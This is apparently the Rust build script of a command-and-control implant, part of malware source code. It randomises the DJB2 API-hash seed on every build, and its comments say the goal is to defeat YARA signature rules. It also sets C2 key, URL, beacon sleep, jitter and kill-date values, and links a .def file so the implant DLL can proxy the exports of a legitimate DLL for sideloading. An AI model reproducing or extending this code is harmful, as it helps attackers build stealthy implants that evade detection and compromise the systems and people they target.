//! Build script — generates per-build constants.
//!
//! 1. Random DJB2 hash seed — avoids the well-known 5381 constant being signatured
//! 2. Compile-time validation that C2_KEY and C2_URL are set
//! 3. Kill date embedding

use std::io::Write;

fn main() {
    let out_dir = std::env::var("OUT_DIR").unwrap();

    // ── Generate random hash seed ────────────────────────────────────
    // A different seed on every build means the API hashes in the binary
    // are unique — YARA rules matching known djb2 constants won't match.
    let seed: u32 = {
        let mut buf = [0u8; 4];
        // Use /dev/urandom on Linux (build machine), or time-based fallback
        if let Ok(mut f) = std::fs::File::open("/dev/urandom") {
            use std::io::Read;
            let _ = f.read_exact(&mut buf);
        } else {
            // Fallback: use PID + timestamp
            let t = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos() as u32;
            buf = t.to_le_bytes();
        }
        u32::from_le_bytes(buf)
    };

    // Avoid zero seed (would make all hashes the same)
    let seed = if seed == 0 { 0xDEAD_BEEF } else { seed };

    let seed_path = format!("{out_dir}/hash_seed.rs");
    let mut f = std::fs::File::create(&seed_path).unwrap();
    writeln!(f, "pub const HASH_SEED: u32 = 0x{seed:08X};").unwrap();

    // ── Validate required compile-time config ────────────────────────
    // C2_KEY must be set for release builds — we refuse to compile with
    // the all-zeros default key.
    if std::env::var("PROFILE").unwrap_or_default() == "release" {
        if std::env::var("C2_KEY").is_err() || std::env::var("C2_KEY").unwrap().is_empty() {
            // In release mode, require a real PSK
            println!("cargo:warning=C2_KEY not set — set it to a 64-char hex string for release builds");
            // Don't error for now — allow building without for testing
            // To enforce: uncomment the next line
            // panic!("C2_KEY must be set for release builds");
        }
        if std::env::var("C2_URL").is_err() {
            println!("cargo:warning=C2_URL not set — implant will use https://127.0.0.1:443/api/v1/health");
        }
    }

    println!("cargo:rerun-if-env-changed=C2_KEY");
    println!("cargo:rerun-if-env-changed=C2_URL");
    println!("cargo:rerun-if-env-changed=C2_UA");
    println!("cargo:rerun-if-env-changed=C2_SLEEP");
    println!("cargo:rerun-if-env-changed=C2_JITTER");
    println!("cargo:rerun-if-env-changed=C2_KILL_DATE");
    println!("cargo:rerun-if-env-changed=C2_PROFILE_DATA");
    println!("cargo:rerun-if-env-changed=C2_REG_TOKEN");
    println!("cargo:rerun-if-env-changed=SCRAPCODE_PROXY_DEF");

    // ── DLL proxy exports ───────────────────────────────────────────
    // If SCRAPCODE_PROXY_DEF is set, pass the .def file to the linker
    // so our DLL re-exports the original DLL's functions.
    if let Ok(def_path) = std::env::var("SCRAPCODE_PROXY_DEF") {
        if std::path::Path::new(&def_path).exists() {
            println!("cargo:rustc-cdylib-link-arg={def_path}");
            println!("cargo:rerun-if-changed={def_path}");
        }
    }
}
